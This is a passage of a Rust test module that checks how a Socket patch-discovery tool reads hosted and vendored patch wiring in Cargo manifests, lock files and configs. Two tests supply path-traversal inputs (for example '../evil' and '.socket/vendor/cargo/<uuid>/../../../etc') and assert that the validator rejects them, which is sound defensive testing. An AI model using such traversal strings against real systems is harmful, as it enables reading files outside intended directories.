        p.write(".cargo/config.toml", registry_block(UUID_A));
        let out = run(&p).await;
        assert_eq!(out.unlocked_pins.len(), 1, "{:#?}", out.unlocked_pins);
        let pin = &out.unlocked_pins[0];
        assert_eq!(pin.file, std::path::PathBuf::from("Cargo.toml"));
        assert_eq!(pin.version_reqs, vec!["1".to_string(), "1.0".to_string()]);
        assert!(pin.excluded_reqs.is_empty());
        assert_eq!(diag_codes(&out), vec![DIAG_REF_UNATTRIBUTABLE]);
        assert!(
            out.diagnostics[0]
                .detail
                .starts_with("Cargo.toml, crates/a/Cargo.toml, crates/b/Cargo.toml: serde"),
            "{}",
            out.diagnostics[0].detail
        );
    }

    /// Members only matter to Socket wiring, so a project with a lock that
    /// resolves nothing from a Socket patch server — or no lock and no
    /// `socket-patch-` pin anywhere — reads no member manifest as discovery's
    /// own (none in [`Discovery::read`], which the full run collects).
    #[tokio::test]
    async fn members_are_read_only_when_socket_wiring_could_need_them() {
        let member_read = |out: &Discovery| {
            out.read
                .iter()
                .any(|r| r.file == std::path::Path::new("crates/a/Cargo.toml"))
        };
        // A plain lock: no walk.
        let p = Project::new();
        workspace_with_member(&p, "serde = \"1\"");
        p.write(
            "Cargo.lock",
            lock(&[("serde", "1.0.1", Some(CRATES_IO), Some(CKSUM))]),
        );
        assert!(!member_read(&p.discover().await));
        // No lock, no pin anywhere: walked, not adopted.
        let p = Project::new();
        workspace_with_member(&p, "serde = \"1\"");
        assert!(!member_read(&p.discover().await));
        // A Socket-sourced lock entry: read.
        let p = Project::new();
        workspace_with_member(&p, "serde = \"1\"");
        p.write(
            "Cargo.lock",
            lock(&[("serde", "1.0.1", Some(&index(UUID_A)), Some(CKSUM))]),
        );
        assert!(member_read(&p.discover().await));
        // No lock, a member pin: read.
        let p = Project::new();
        workspace_with_member(&p, &pinned("serde", "1", UUID_A));
        assert!(member_read(&p.discover().await));
        // A stale crates.io lock beside a member pin still reads the member,
        // so the pin is diagnosed (a stale lock or a server outside the
        // allowlist) and its uuid recognized.
        let p = Project::new();
        workspace_with_member(&p, &pinned("serde", "1", UUID_A));
        p.write(
            "Cargo.lock",
            lock(&[("serde", "1.0.1", Some(CRATES_IO), Some(CKSUM))]),
        );
        let out = p.discover().await;
        assert!(member_read(&out));
        assert!(
            out.diagnostics
                .iter()
                .any(|d| d.code == DIAG_REF_UNATTRIBUTABLE),
            "{:?}",
            out.diagnostics
        );
    }

    /// A rotated grant token in the definition is the same patch.
    #[tokio::test]
    async fn rotated_token_in_the_definition_still_agrees() {
        let p = Project::new();
        p.write("Cargo.toml", manifest(&pinned("serde", "1", UUID_A)));
        p.write(
            "Cargo.lock",
            lock(&[("serde", "1.0.1", Some(&index(UUID_A)), Some(CKSUM))]),
        );
        p.write(
            ".cargo/config.toml",
            format!(
                "[registries.socket-patch-{UUID_A}]\nindex = \"sparse+https://patch.socket.dev/patch-registry/cargo/other-token/{UUID_A}/index/\"\n"
            ),
        );
        let out = run(&p).await;
        assert_refs(
            &out,
            &[("pkg:cargo/serde@1.0.1", UUID_A, WiringMode::Hosted)],
        );
    }

    /// Definitions alone never make a ref; a pin with no Socket-sourced lock
    /// entry is diagnosed, not guessed at.
    #[tokio::test]
    async fn definitions_and_unresolved_pins_are_not_refs() {
        // Definition only, crates.io lock.
        let p = Project::new();
        p.write(".cargo/config.toml", registry_block(UUID_A));
        p.write("Cargo.toml", manifest("serde = \"1\""));
        p.write(
            "Cargo.lock",
            lock(&[("serde", "1.0.1", Some(CRATES_IO), Some(CKSUM))]),
        );
        let out = run(&p).await;
        assert_refs(&out, &[]);
        assert!(out.diagnostics.is_empty(), "{:#?}", out.diagnostics);
        // The leftover definition names the patch on the Socket host: it is
        // recognized, so a ledger claim for it is dead (rule 11).
        assert_eq!(
            out.hosted_claim("pkg:cargo/serde@1.0.1", UUID_A),
            Some(false)
        );

        // Pin, but no lock at all / a lock resolving crates.io.
        for with_lock in [false, true] {
            let p = Project::new();
            p.write(".cargo/config.toml", registry_block(UUID_A));
            p.write("Cargo.toml", manifest(&pinned("serde", "1", UUID_A)));
            if with_lock {
                p.write(
                    "Cargo.lock",
                    lock(&[("serde", "1.0.1", Some(CRATES_IO), Some(CKSUM))]),
                );
            }
            let out = run(&p).await;
            assert_refs(&out, &[]);
            assert_eq!(
                diag_codes(&out),
                vec![DIAG_REF_UNATTRIBUTABLE],
                "{with_lock}"
            );
            // With NO lock the pin is `rewrite_cargo`'s own `LockCommit::Absent`
            // output (a library that gitignores Cargo.lock): live wiring for a
            // ledger record whose version satisfies the requirement. A lock
            // resolving crates.io positively says otherwise.
            assert_eq!(
                out.hosted_claim("pkg:cargo/serde@1.0.1", UUID_A),
                Some(!with_lock),
                "{with_lock}"
            );
            assert_eq!(
                out.hosted_claim("pkg:cargo/serde@2.0.0", UUID_A),
                Some(false),
                "{with_lock}: outside the manifest requirement"
            );
            assert_eq!(
                out.hosted_claim("pkg:cargo/serde@1.0.1", UUID_B),
                None,
                "{with_lock}: another patch is not mentioned at all"
            );
        }

        // Lockless, but not every declaration routes to the patch registry
        // (a plain crates.io declaration too), or the registry is defined for
        // another patch: dead.
        for (deps, config) in [
            (
                format!(
                    "{}\n[dev-dependencies]\nserde = \"1\"",
                    pinned("serde", "1", UUID_A)
                ),
                registry_block(UUID_A),
            ),
            (
                pinned("serde", "1", UUID_A),
                registry_block(UUID_B).replace(
                    &format!("socket-patch-{UUID_B}"),
                    &format!("socket-patch-{UUID_A}"),
                ) + &registry_block(UUID_A).replace(&format!("socket-patch-{UUID_A}]"), "unused]"),
            ),
        ] {
            let p = Project::new();
            p.write(".cargo/config.toml", &config);
            p.write("Cargo.toml", manifest(&deps));
            let out = run(&p).await;
            assert_refs(&out, &[]);
            assert_eq!(
                out.hosted_claim("pkg:cargo/serde@1.0.1", UUID_A),
                Some(false),
                "{deps}\n{config}"
            );
        }

        // A malformed socket-patch-* registry name.
        let p = Project::new();
        p.write(
            "Cargo.toml",
            manifest("serde = { version = \"1\", registry = \"socket-patch-UUID\" }"),
        );
        let out = run(&p).await;
        assert_eq!(diag_codes(&out), vec![DIAG_REF_INVALID]);
    }

    /// `[patch.crates-io] x = { registry = "socket-patch-<U>" }` (hand-wired)
    /// is a declaration cargo honors.
    #[tokio::test]
    async fn patch_table_registry_pin_counts_as_the_declaration() {
        let p = Project::new();
        p.write(
            "Cargo.toml",
            format!(
                "{}\n[patch.crates-io]\n{}\n",
                manifest("serde = \"1\""),
                pinned("serde", "1", UUID_A)
            ),
        );
        p.write(
            "Cargo.lock",
            lock(&[("serde", "1.0.1", Some(&index(UUID_A)), Some(CKSUM))]),
        );
        let out = run(&p).await;
        assert_refs(
            &out,
            &[("pkg:cargo/serde@1.0.1", UUID_A, WiringMode::Hosted)],
        );
        assert!(out.diagnostics.is_empty(), "{:#?}", out.diagnostics);
        // The crates.io declaration is what the entry redirects: not unpinned.
        assert!(out.unattested.is_empty(), "{:#?}", out.unattested);

        // An explicit `registry = "crates-io"` is crates.io, so a
        // `[patch."<crates.io URL>"]` pin redirects it too.
        let p = Project::new();
        p.write(
            "Cargo.toml",
            format!(
                "{}\n[patch.\"https://github.com/rust-lang/crates.io-index\"]\n{}\n",
                manifest("serde = { version = \"1\", registry = \"crates-io\" }"),
                pinned("serde", "1", UUID_A)
            ),
        );
        p.write(
            "Cargo.lock",
            lock(&[("serde", "1.0.1", Some(&index(UUID_A)), Some(CKSUM))]),
        );
        let out = run(&p).await;
        assert_refs(
            &out,
            &[("pkg:cargo/serde@1.0.1", UUID_A, WiringMode::Hosted)],
        );
        assert!(out.unattested.is_empty(), "{:#?}", out.unattested);

        // A declaration from ANOTHER registry is not redirected by
        // `[patch.crates-io]`: cargo builds my-corp's serde for it.
        let p = Project::new();
        p.write(
            "Cargo.toml",
            format!(
                "{}\n[patch.crates-io]\n{}\n",
                manifest("serde = \"1\"\nalt = { package = \"serde\", version = \"1\", registry = \"my-corp\" }"),
                pinned("serde", "1", UUID_A)
            ),
        );
        p.write(
            "Cargo.lock",
            lock(&[("serde", "1.0.1", Some(&index(UUID_A)), Some(CKSUM))]),
        );
        let out = run(&p).await;
        assert_eq!(out.unattested.len(), 1, "{:#?}", out.unattested);
        assert!(
            out.unattested[0].detail.contains("from registry `my-corp`"),
            "{:#?}",
            out.unattested
        );
    }

    /// A registry pin in the effective config's `[patch]` counts as a
    /// declaration for a crate the manifest declares without one.
    #[tokio::test]
    async fn config_patch_registry_pin_counts_for_a_declared_crate() {
        let p = Project::new();
        p.write("Cargo.toml", manifest("serde = \"1\""));
        p.write(
            ".cargo/config.toml",
            format!("[patch.crates-io]\n{}\n", pinned("serde", "1", UUID_A)),
        );
        p.write(
            "Cargo.lock",
            lock(&[("serde", "1.0.1", Some(&index(UUID_A)), Some(CKSUM))]),
        );
        let out = run(&p).await;
        assert_refs(
            &out,
            &[("pkg:cargo/serde@1.0.1", UUID_A, WiringMode::Hosted)],
        );
        assert!(out.diagnostics.is_empty(), "{:#?}", out.diagnostics);
        assert!(out.unattested.is_empty(), "{:#?}", out.unattested);
    }

    #[tokio::test]
    async fn unsafe_lock_coordinates_are_diagnosed() {
        let p = Project::new();
        p.write(
            "Cargo.lock",
            lock(&[
                ("../evil", "1.0.0", Some(&index(UUID_A)), Some(CKSUM)),
                ("serde", "../1.0.0", Some(&index(UUID_A)), Some(CKSUM)),
            ]),
        );
        let out = run(&p).await;
        assert_refs(&out, &[]);
        assert_eq!(diag_codes(&out), vec![DIAG_REF_INVALID, DIAG_REF_INVALID]);
    }

    #[tokio::test]
    async fn malformed_files_are_diagnosed_not_fatal() {
        let p = Project::new();
        p.write("Cargo.lock", "[[package]\nname = ");
        p.write("Cargo.toml", "[dependencies\nserde = ");
        p.write(".cargo/config.toml", "= = =");
        let out = run(&p).await;
        assert_refs(&out, &[]);
        assert_eq!(
            diag_codes(&out),
            vec![
                DIAG_LOCKFILE_UNPARSEABLE,
                DIAG_LOCKFILE_UNPARSEABLE,
                DIAG_LOCKFILE_UNPARSEABLE
            ]
        );
        let mut files: Vec<_> = out.diagnostics.iter().map(|d| d.file.clone()).collect();
        files.sort();
        assert_eq!(
            files,
            [".cargo/config.toml", "Cargo.lock", "Cargo.toml"]
                .map(std::path::PathBuf::from)
                .to_vec()
        );

        // Well-formed TOML of the wrong shape: silently nothing.
        let p = Project::new();
        p.write("Cargo.lock", "package = 3\n");
        p.write("Cargo.toml", "dependencies = \"x\"\npatch = 1\n");
        p.write(
            ".cargo/config.toml",
            "patch = { crates-io = 5 }\nregistries = []\n",
        );
        let out = run(&p).await;
        assert_refs(&out, &[]);
        assert!(out.diagnostics.is_empty(), "{:#?}", out.diagnostics);
    }

    // ── vendored ─────────────────────────────────────────────────────

    /// The pre-v5 shape `vendor`'s cargo backend wrote (still honored): a
    /// project-config `[patch]` entry plus an untagged detached (sourceless)
    /// lock entry.
    #[tokio::test]
    async fn vendored_patch_entry_with_detached_lock_entry() {
        let rel = vendor_path(UUID_A, "cfg-if-1.0.4");
        let p = Project::new();
        p.write(".cargo/config.toml", patch_config(&[("cfg-if", &rel)]));
        p.write("Cargo.toml", manifest("cfg-if = \"1\""));
        p.write("Cargo.lock", lock(&[("cfg-if", "1.0.4", None, None)]));
        let out = run(&p).await;
        assert_refs(
            &out,
            &[("pkg:cargo/cfg-if@1.0.4", UUID_A, WiringMode::Vendored)],
        );
        assert!(out.diagnostics.is_empty(), "{:#?}", out.diagnostics);
        let r = &out.refs[0];
        assert_eq!(
            r.source_file,
            std::path::PathBuf::from(".cargo/config.toml")
        );
        assert_eq!(r.artifact_rel.as_deref(), Some(rel.as_str()));
    }

    /// Every spelling of the config entry (inline table, sub-table,
    /// `[patch] crates-io = {…}`, `./` and backslash paths, trailing slash,
    /// a renamed `package =`, a pre-release version) and no lock at all.
    #[tokio::test]
    async fn vendored_spellings_and_lockless_projects() {
        let configs = [
            patch_config(&[("serde", &vendor_path(UUID_A, "serde-1.0.0-rc.1"))]),
            format!(
                "[patch.crates-io.serde]\npath = \"./{}/\"\n",
                vendor_path(UUID_A, "serde-1.0.0-rc.1")
            ),
            format!(
                "[patch]\ncrates-io = {{ serde = {{ path = '{}' }} }}\n",
                vendor_path(UUID_A, "serde-1.0.0-rc.1").replace('/', "\\")
            ),
            format!(
                "[patch.crates-io]\nalias = {{ package = \"serde\", path = \"{}\" }}\n",
                vendor_path(UUID_A, "serde-1.0.0-rc.1")
            ),
        ];
        for config in configs {
            let p = Project::new();
            p.write(".cargo/config.toml", &config);
            let out = run(&p).await;
            assert_refs(
                &out,
                &[("pkg:cargo/serde@1.0.0-rc.1", UUID_A, WiringMode::Vendored)],
            );
            assert!(
                out.diagnostics.is_empty(),
                "{config}: {:#?}",
                out.diagnostics
            );
        }
    }

    /// Cargo reads `.cargo/config` instead of `config.toml` when both
    /// exist: only the legacy file's wiring counts, the ignored file's is
    /// diagnosed.
    #[tokio::test]
    async fn legacy_config_wins_and_the_ignored_file_is_diagnosed() {
        let p = Project::new();
        p.write(
            ".cargo/config",
            patch_config(&[("serde", &vendor_path(UUID_A, "serde-1.0.0"))]),
        );
        p.write(
            ".cargo/config.toml",
            patch_config(&[("libc", &vendor_path(UUID_B, "libc-0.2.0"))]),
        );
        let out = run(&p).await;
        assert_refs(
            &out,
            &[("pkg:cargo/serde@1.0.0", UUID_A, WiringMode::Vendored)],
        );
        assert_eq!(
            out.refs[0].source_file,
            std::path::PathBuf::from(".cargo/config")
        );
        assert_eq!(diag_codes(&out), vec![DIAG_REF_INVALID]);
        assert_eq!(
            out.diagnostics[0].file,
            std::path::PathBuf::from(".cargo/config.toml")
        );
    }

    /// An ignored `config.toml` holding only a Socket registry definition
    /// (no vendored `[patch]`) is still Socket-shaped, so it is diagnosed.
    #[tokio::test]
    async fn ignored_config_toml_with_only_a_registry_definition_is_diagnosed() {
        let p = Project::new();
        p.write(".cargo/config", "[build]\njobs = 1\n");
        p.write(".cargo/config.toml", registry_block(UUID_A));
        let out = run(&p).await;
        assert_refs(&out, &[]);
        assert_eq!(diag_codes(&out), vec![DIAG_REF_INVALID]);
        assert_eq!(
            out.diagnostics[0].file,
            std::path::PathBuf::from(".cargo/config.toml")
        );
    }

    /// A `[patch]` in the root manifest itself (hand-wired) is honored by
    /// cargo too.
    #[tokio::test]
    async fn manifest_patch_table_is_read() {
        let p = Project::new();
        p.write(
            "Cargo.toml",
            format!(
                "{}\n[patch.crates-io]\nserde = {{ path = \"{}\" }}\n",
                manifest("serde = \"1\""),
                vendor_path(UUID_A, "serde-1.0.0")
            ),
        );
        let out = run(&p).await;
        assert_refs(
            &out,
            &[("pkg:cargo/serde@1.0.0", UUID_A, WiringMode::Vendored)],
        );
        assert_eq!(
            out.refs[0].source_file,
            std::path::PathBuf::from("Cargo.toml")
        );
    }

    /// The v5 `vendor` output: the root manifest's `[patch.crates-io]`,
    /// including a SECOND vendored version of the same crate under the
    /// Socket-owned `<name>-socket-<uuid8>` key with `package =` — both
    /// attest, key-agnostically, with no project config at all.
    #[tokio::test]
    async fn v5_manifest_wiring_with_two_versions_attests_both() {
        let p = Project::new();
        p.write(
            "Cargo.toml",
            format!(
                "{}\n[patch.crates-io]\ncfg-if = {{ path = \"{}\" }}\n\
                 cfg-if-socket-0a1b2c3d = {{ package = \"cfg-if\", path = \"{}\" }}\n",
                manifest("cfg-if = \"1\"\nold = { package = \"cfg-if\", version = \"0.1\" }"),
                vendor_path(UUID_A, "cfg-if-1.0.4"),
                vendor_path(UUID_B, "cfg-if-0.1.10"),
            ),
        );
        p.write(
            "Cargo.lock",
            lock(&[
                ("cfg-if", "0.1.10", None, None),
                ("cfg-if", "1.0.4", None, None),
            ]),
        );
        let out = run(&p).await;
        let mut want = vec![
            ("pkg:cargo/cfg-if@0.1.10", UUID_B, WiringMode::Vendored),
            ("pkg:cargo/cfg-if@1.0.4", UUID_A, WiringMode::Vendored),
        ];
        want.sort();
        assert_refs(&out, &want);
        assert!(out.diagnostics.is_empty(), "{:#?}", out.diagnostics);
        assert!(out
            .refs
            .iter()
            .all(|r| r.source_file == std::path::Path::new("Cargo.toml")));
    }

    /// Half-migrated (the legacy config entry could not be removed): the
    /// manifest and the pre-v5 config wire the SAME copy — one package,
    /// one patch, no conflict.
    #[tokio::test]
    async fn half_migrated_manifest_and_legacy_config_agree() {
        let rel = vendor_path(UUID_A, "cfg-if-1.0.4");
        for key in ["cfg-if-socket-aaaaaaaa", "cfg-if"] {
            let p = Project::new();
            p.write(
                "Cargo.toml",
                format!(
                    "{}\n[patch.crates-io]\n{key} = {{ package = \"cfg-if\", path = \"{rel}\" }}\n",
                    manifest("cfg-if = \"1\"")
                ),
            );
            p.write(".cargo/config.toml", patch_config(&[("cfg-if", &rel)]));
            p.write("Cargo.lock", lock(&[("cfg-if", "1.0.4", None, None)]));
            let out = p.discover().await;
            let triples = ref_triples(&out);
            assert!(
                triples
                    .iter()
                    .all(|t| t.0 == "pkg:cargo/cfg-if@1.0.4" && t.1 == UUID_A),
                "{triples:?}"
            );
            assert!(!triples.is_empty());
            assert!(out.diagnostics.is_empty(), "{key}: {:#?}", out.diagnostics);
        }
    }

    /// Cargo lets a config `[patch]` item replace the manifest item with the
    /// same key: a Socket manifest entry whose key a user config entry
    /// redefines is dead wiring (the user's path builds, and the lock looks
    /// identical), so it is never attested.
    #[tokio::test]
    async fn manifest_entry_shadowed_by_a_same_key_config_entry_is_not_a_ref() {
        let rel = vendor_path(UUID_A, "cfg-if-1.0.4");
        let p = Project::new();
        p.write(
            "Cargo.toml",
            format!(
                "{}\n[patch.crates-io]\ncfg-if-socket-aaaaaaaa = {{ package = \"cfg-if\", path = \"{rel}\" }}\n",
                manifest("cfg-if = \"1\"")
            ),
        );
        p.write(
            ".cargo/config.toml",
            "[patch.crates-io]\ncfg-if-socket-aaaaaaaa = { package = \"cfg-if\", path = \"../cfg-if\" }\n",
        );
        p.write("Cargo.lock", lock(&[("cfg-if", "1.0.4", None, None)]));
        let out = p.discover().await;
        assert!(ref_triples(&out).is_empty(), "{:?}", ref_triples(&out));
        assert!(
            out.diagnostics.iter().any(|d| d
                .detail
                .contains("redefines `[patch]` key `cfg-if-socket-aaaaaaaa`")),
            "{:#?}",
            out.diagnostics
        );
    }

    /// A `[patch."<crates.io URL>"]` table replaces `[patch.crates-io]`
    /// wholesale in cargo: the Socket entry under `crates-io` is dead.
    #[tokio::test]
    async fn manifest_entry_under_a_url_replaced_crates_io_table_is_not_a_ref() {
        let rel = vendor_path(UUID_A, "cfg-if-1.0.4");
        let p = Project::new();
        p.write(
            "Cargo.toml",
            format!(
                "{}\n[patch.crates-io]\ncfg-if-socket-aaaaaaaa = {{ package = \"cfg-if\", path = \"{rel}\" }}\n\n\
                 [patch.\"https://github.com/rust-lang/crates.io-index\"]\nitoa = {{ path = \"../itoa\" }}\n",
                manifest("cfg-if = \"1\"")
            ),
        );
        p.write("Cargo.lock", lock(&[("cfg-if", "1.0.4", None, None)]));
        let out = p.discover().await;
        assert!(ref_triples(&out).is_empty(), "{:?}", ref_triples(&out));
        assert!(
            out.diagnostics
                .iter()
                .any(|d| d.detail.contains("replaces `[patch.crates-io]`")),
            "{:#?}",
            out.diagnostics
        );
    }

    /// A Socket-shaped key whose `package` names ANOTHER crate than the
    /// copy leaf is not a reference (the leaf must be `<package>-<ver>`).
    #[tokio::test]
    async fn v5_socket_key_with_a_mismatched_package_is_not_a_ref() {
        let p = Project::new();
        p.write(
            "Cargo.toml",
            format!(
                "{}\n[patch.crates-io]\ncfg-if-socket-7c8d9e0f = {{ package = \"libc\", path = \"{}\" }}\n",
                manifest("cfg-if = \"1\""),
                vendor_path(UUID_A, "cfg-if-1.0.4"),
            ),
        );
        p.write("Cargo.lock", lock(&[("cfg-if", "1.0.4", None, None)]));
        let out = run(&p).await;
        assert_refs(&out, &[]);
        assert_eq!(diag_codes(&out), vec![DIAG_REF_INVALID]);
    }

    /// The lock is the liveness truth source: a registry-sourced entry
    /// (re-resolved / hosted takeover) or a missing one (`[[patch.unused]]`)
    /// means the copy is not built.
    #[tokio::test]
    async fn vendored_entry_the_lock_does_not_build_is_not_a_ref() {
        let rel = vendor_path(UUID_A, "serde-1.0.0");
        let unused = format!(
            "{}\n[[patch.unused]]\nname = \"serde\"\nversion = \"1.0.0\"\n",
            lock(&[("serde", "0.9.0", Some(CRATES_IO), Some(CKSUM))])
        );
        // REGRESSION: the user's own path dependency on the crate is ALSO
        // sourceless — cargo builds it and records the vendored `[patch]`
        // as unused (the exact lock real cargo 1.97 writes for
        // `serde = { path = "my-serde" }` beside the stale `[patch]`).
        // Before, the sourceless entry alone made this a ref, and `vex`
        // attested `(vendored)` for a copy the build never compiles.
        let shadowed_by_path_dep = format!(
            "{}\n[[patch.unused]]\nname = \"serde\"\nversion = \"1.0.0\"\n",
            lock(&[("serde", "1.0.0", None, None)])
        );
        for lock_text in [
            lock(&[("serde", "1.0.0", Some(CRATES_IO), Some(CKSUM))]),
            unused,
            lock(&[("serde", "1.0.1", None, None)]),
            shadowed_by_path_dep,
        ] {
            let p = Project::new();
            p.write(".cargo/config.toml", patch_config(&[("serde", &rel)]));
            p.write("Cargo.lock", &lock_text);
            let out = run(&p).await;
            assert_refs(&out, &[]);
            assert_eq!(diag_codes(&out), vec![DIAG_REF_INVALID], "{lock_text}");
            // The unbuilt copy's patch is RECOGNIZED: a vendor ledger entry
            // for it is dead, not kept alive by the config naming the dir.
            assert_eq!(
                out.vendored_claim("pkg:cargo/serde@1.0.0", UUID_A, &rel),
                Some(false),
                "{lock_text}"
            );
        }
    }

    /// Hosted takeover of a vendored crate: the lock's Socket source is the
    /// ref; the stale `[patch]` entry is diagnosed.
    #[tokio::test]
    async fn hosted_takeover_leaves_only_the_hosted_ref() {
        let p = Project::new();
        p.write(
            ".cargo/config.toml",
            format!(
                "{}\n{}",
                patch_config(&[("serde", &vendor_path(UUID_B, "serde-1.0.0"))]),
                registry_block(UUID_A)
            ),
        );
        p.write("Cargo.toml", manifest(&pinned("serde", "1", UUID_A)));
        p.write(
            "Cargo.lock",
            lock(&[("serde", "1.0.0", Some(&index(UUID_A)), Some(CKSUM))]),
        );
        let out = run(&p).await;
        assert_refs(
            &out,
            &[("pkg:cargo/serde@1.0.0", UUID_A, WiringMode::Hosted)],
        );
        assert_eq!(diag_codes(&out), vec![DIAG_REF_INVALID]);
    }

    #[tokio::test]
    async fn vendored_path_traversal_and_mismatches_are_rejected() {
        let a = UUID_A;
        for path in [
            format!("../.socket/vendor/cargo/{a}/serde-1.0.0"),
            format!("/abs/.socket/vendor/cargo/{a}/serde-1.0.0"),
            format!("sub/.socket/vendor/cargo/{a}/serde-1.0.0"),
            format!(".socket/vendor/cargo/{a}/../../../etc"),
            format!(".socket/vendor/cargo/{a}/serde-1.0.0/../../x"),
            ".socket/vendor/cargo/not-a-uuid/serde-1.0.0".to_string(),
            format!(".socket/vendor/cargo/{}/serde-1.0.0", a.to_uppercase()),
            // Wrong ecosystem dir.
            format!(".socket/vendor/npm/{a}/serde-1.0.0.tgz"),
            // Leaf names a different crate / nested leaf / no version.
            format!(".socket/vendor/cargo/{a}/evil-1.0.0"),
            format!(".socket/vendor/cargo/{a}/serde-1.0.0/src"),
            format!(".socket/vendor/cargo/{a}/serde"),
            format!(".socket/vendor/cargo/{a}/serde-"),
            format!(".socket/vendor/cargo/{a}"),
        ] {
            let p = Project::new();
            p.write(".cargo/config.toml", patch_config(&[("serde", &path)]));
            let out = run(&p).await;
            assert_refs(&out, &[]);
            assert_eq!(diag_codes(&out), vec![DIAG_REF_INVALID], "{path}");
        }
    }

    /// User paths, git patches and the uuid-less legacy redirect copies are
    /// silently not ours.
    #[tokio::test]
    async fn non_socket_patch_entries_are_ignored() {
        let p = Project::new();
        p.write(
            ".cargo/config.toml",
            "[patch.crates-io]\n\
             a = { path = \"../forks/a\" }\n\
             b = { git = \"https://github.com/x/b\" }\n\
             c = { path = \".socket/cargo-patches/c-1.0.0\" }\n\
             d = \"1.0\"\n",
        );
        let out = run(&p).await;
        assert_refs(&out, &[]);
        assert!(out.diagnostics.is_empty(), "{:#?}", out.diagnostics);
    }

    /// Hosted and vendored wiring for different crates in one project, via
    /// the full orchestrator.
    #[tokio::test]
    async fn hosted_and_vendored_together_through_discover() {
        let p = Project::new();
        p.write(
            ".cargo/config.toml",
            format!(
                "{}\n{}",
                patch_config(&[("cfg-if", &vendor_path(UUID_B, "cfg-if-1.0.4"))]),
                registry_block(UUID_A)
            ),
        );
        p.write(
            "Cargo.toml",
            manifest(&format!("{}\ncfg-if = \"1\"", pinned("serde", "1", UUID_A))),
        );
        p.write(
            "Cargo.lock",
            lock(&[
                ("cfg-if", "1.0.4", None, None),
                ("serde", "1.0.190", Some(&index(UUID_A)), Some(CKSUM)),
                ("libc", "0.2.0", Some(CRATES_IO), Some(CKSUM)),
            ]),
        );
        let out = p.discover().await;
        assert_eq!(
            ref_triples(&out),
            {
                let mut v = vec![
                    hosted("pkg:cargo/serde@1.0.190", UUID_A),
                    (
                        "pkg:cargo/cfg-if@1.0.4".to_string(),
                        UUID_B.to_string(),
                        WiringMode::Vendored,
                    ),
                ];
                v.sort();
                v
            },
            "{:#?}",
            out.diagnostics
        );
        assert!(out.diagnostics.is_empty(), "{:#?}", out.diagnostics);
    }

    // ── tagged vendored versions ─────────────────────────────────────

    fn socket_manifest(rel: &str) -> String {
        format!(
            "{}\n[patch.crates-io]\ncfg-if-socket-aaaaaaaa = {{ package = \"cfg-if\", path = \"{rel}\" }}\n",
            manifest("cfg-if = \"1\"")
        )
    }

    /// The v5 shape: the lock's detached entry carries the copy's tagged
    /// version. The purl is the tag stripped; a pre-release and a version
    /// with its own build metadata read the same way.
    #[tokio::test]
    async fn tagged_lock_version_is_the_identity() {
        for version in ["1.0.4", "1.0.0-rc.1", "2.0.1+zstd.1.5.2"] {
            let rel = vendor_path(UUID_A, &format!("cfg-if-{version}"));
            let tagged = crate::vendor::cargo_tag::tag_version(version, UUID_A);
            let p = Project::new();
            p.write("Cargo.toml", socket_manifest(&rel));
            p.write("Cargo.lock", lock(&[("cfg-if", &tagged, None, None)]));
            let out = run(&p).await;
            let purl = format!("pkg:cargo/cfg-if@{version}");
            assert_refs(&out, &[(purl.as_str(), UUID_A, WiringMode::Vendored)]);
            assert!(
                out.diagnostics.is_empty(),
                "{version}: {:#?}",
                out.diagnostics
            );
        }
    }

    /// A detached entry tagged for ANOTHER uuid: cargo builds a different
    /// copy than the wiring names — no ref, and the ledger entry for the
    /// named copy is dead.
    #[tokio::test]
    async fn lock_tag_for_another_uuid_is_dead_wiring() {
        let rel = vendor_path(UUID_A, "cfg-if-1.0.4");
        let p = Project::new();
        p.write("Cargo.toml", socket_manifest(&rel));
        p.write(
            "Cargo.lock",
            lock(&[("cfg-if", &format!("1.0.4+socket.{UUID_B}"), None, None)]),
        );
        let out = run(&p).await;
        assert_refs(&out, &[]);
        assert_eq!(
            diag_codes(&out),
            vec![DIAG_REF_INVALID, DIAG_REF_UNATTRIBUTABLE],
            "{:#?}",
            out.diagnostics
        );
        assert!(out.diagnostics.iter().any(|d| d.detail.contains(UUID_B)));
        assert_eq!(
            out.vendored_claim("pkg:cargo/cfg-if@1.0.4", UUID_A, &rel),
            Some(false)
        );
    }

    /// A tagged lock entry no visible wiring points at is diagnosed, never
    /// attested from the lock alone.
    #[tokio::test]
    async fn tagged_lock_entry_without_wiring_is_unattributable() {
        let p = Project::new();
        p.write("Cargo.toml", manifest("cfg-if = \"1\""));
        p.write(
            "Cargo.lock",
            lock(&[("cfg-if", &format!("1.0.4+socket.{UUID_A}"), None, None)]),
        );
        let out = run(&p).await;
        assert_refs(&out, &[]);
        assert_eq!(diag_codes(&out), vec![DIAG_REF_UNATTRIBUTABLE]);
    }

    /// The copy's own `Cargo.toml` tag decides an UNTAGGED sourceless lock
    /// entry: it is the pre-tag vendored shape only beside an untagged (or
    /// missing — verification reports that) copy; beside a tagged or
    /// unreadable copy it is some other crate cargo built. A copy tagged for
    /// another uuid than its path is dead wiring whatever the lock says.
    #[tokio::test]
    async fn copy_manifest_tag_decides_an_untagged_lock_entry() {
        let rel = vendor_path(UUID_A, "cfg-if-1.0.4");
        let copy_toml = format!("{rel}/Cargo.toml");
        let at = |v: &str| format!("[package]\nname = \"cfg-if\"\nversion = \"{v}\"\n");
        let tag = |u: &str| crate::vendor::cargo_tag::tag_version("1.0.4", u);
        let purl = "pkg:cargo/cfg-if@1.0.4";
        let untagged_lock = lock(&[("cfg-if", "1.0.4", None, None)]);
        let tagged_lock = lock(&[("cfg-if", &tag(UUID_A), None, None)]);

        for (what, copy, lock_text, attests) in [
            ("no copy manifest", None, &untagged_lock, true),
            ("untagged copy", Some(at("1.0.4")), &untagged_lock, true),
            (
                "tagged copy, untagged lock",
                Some(at(&tag(UUID_A))),
                &untagged_lock,
                false,
            ),
            (
                "tagged copy, tagged lock",
                Some(at(&tag(UUID_A))),
                &tagged_lock,
                true,
            ),
            (
                "copy tagged for another uuid",
                Some(at(&tag(UUID_B))),
                &tagged_lock,
                false,
            ),
            (
                "copy tagged for another uuid, untagged lock",
                Some(at(&tag(UUID_B))),
                &untagged_lock,
                false,
            ),
        ] {
            let p = Project::new();
            p.write("Cargo.toml", socket_manifest(&rel));
            p.write("Cargo.lock", lock_text);
            if let Some(copy) = copy {
                p.write(&copy_toml, copy);
            }
            let out = run(&p).await;
            if attests {
                assert_refs(&out, &[(purl, UUID_A, WiringMode::Vendored)]);
                assert!(out.diagnostics.is_empty(), "{what}: {:#?}", out.diagnostics);
            } else {
                assert_refs(&out, &[]);
                assert!(
                    diag_codes(&out).contains(&DIAG_REF_INVALID),
                    "{what}: {:#?}",
                    out.diagnostics
                );
            }
        }

